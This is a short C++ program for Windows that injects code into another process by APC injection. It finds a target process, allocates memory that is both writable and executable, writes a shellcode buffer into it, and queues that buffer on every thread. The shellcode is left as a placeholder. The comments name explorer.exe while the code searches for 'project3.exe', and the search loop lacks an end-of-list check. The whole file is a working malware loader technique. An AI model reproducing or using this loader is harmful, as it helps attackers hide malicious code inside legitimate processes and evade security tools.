#include <iostream>
#include <Windows.h>
#include <TlHelp32.h>
#include <vector>
#include <cstdio>


int main() {

	unsigned char buf[] = "Find your own shellcode!";




	HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS | TH32CS_SNAPTHREAD, 0);
	HANDLE victimprocess = NULL;
	PROCESSENTRY32 processEntry = { sizeof(PROCESSENTRY32) };
	THREADENTRY32 threadEntry = { sizeof(THREADENTRY32) };
	std::vector<DWORD> threadIds;
	SIZE_T shellSize = sizeof(buf);
	HANDLE threadHandle;

	//loop over snapshot and find explorer.exe

	if (Process32First(snapshot, &processEntry)) {
		while (_wcsicmp(processEntry.szExeFile, L"project3.exe") != 0) {
			printf("Still haven't found explorer.exe retrying\n");
			Process32Next(snapshot, &processEntry);
		}
	}
	printf("Explorer.exe found!, opening process and writing memory\n");
	victimprocess = OpenProcess(PROCESS_ALL_ACCESS, 0, processEntry.th32ProcessID);
	LPVOID shellAddress = VirtualAllocEx(victimprocess, NULL, shellSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)shellAddress;
	WriteProcessMemory(victimprocess, shellAddress, buf, shellSize, NULL);
	// looping over each thread to then queueapc on each thread hoping one becomes alertable
	printf("looping over each thread and queuing an apc to it\n");
	if (Thread32First(snapshot, &threadEntry)) {
		do {
			if (threadEntry.th32OwnerProcessID == processEntry.th32ProcessID) {
				threadIds.push_back(threadEntry.th32ThreadID);
			}
		} while (Thread32Next(snapshot, &threadEntry));
	}


	for (DWORD threadid : threadIds) {
		threadHandle = OpenThread(THREAD_SET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, threadid);
		if (!threadHandle) {
			printf("OpenThread failed for %lu (err=%lu)\n", threadid, GetLastError());
			continue;
		}
		if (!QueueUserAPC((PAPCFUNC)apcRoutine, threadHandle, 0)) {
			printf("QueueUserAPC failed for %lu (err=%lu)\n", threadid, GetLastError());
		}

	
		Sleep(1000 * 2);
		CloseHandle(threadHandle);
	}
	return 0;


}
